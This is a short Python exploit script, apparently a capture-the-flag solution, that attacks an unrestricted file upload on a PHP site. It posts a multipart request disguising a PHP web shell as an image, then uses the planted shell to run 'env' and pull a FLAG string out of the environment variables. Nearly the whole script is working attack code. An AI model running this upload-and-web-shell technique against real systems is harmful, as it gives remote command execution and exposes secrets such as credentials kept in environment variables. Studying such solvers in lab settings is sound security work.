import sys, re, uuid, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# Unrestricted upload into the web root: upload a PHP shell, then read the FLAG environment variable
name = 'img%s.php' % uuid.uuid4().hex[:8]
b = uuid.uuid4().hex
body = ('--%s\r\nContent-Disposition: form-data; name="userfile"; filename="%s"\r\nContent-Type: image/png\r\n\r\n'
        '<?php system($_GET["c"]); ?>\r\n--%s\r\nContent-Disposition: form-data; name="submit"\r\n\r\nUpload Image\r\n--%s--\r\n' % (b, name, b, b)).encode()
r = urllib.request.Request(base + '/index.php', body, {'Content-Type': 'multipart/form-data; boundary=' + b})
assert 'successfully uploaded' in urllib.request.urlopen(r).read().decode()
out = urllib.request.urlopen(base + '/upload/%s?c=%s' % (name, urllib.parse.quote('env'))).read().decode()
m = re.search(r'FLAG\{[^}]+\}', out)
if not m: print(out); sys.exit(1)
print(m.group(0))
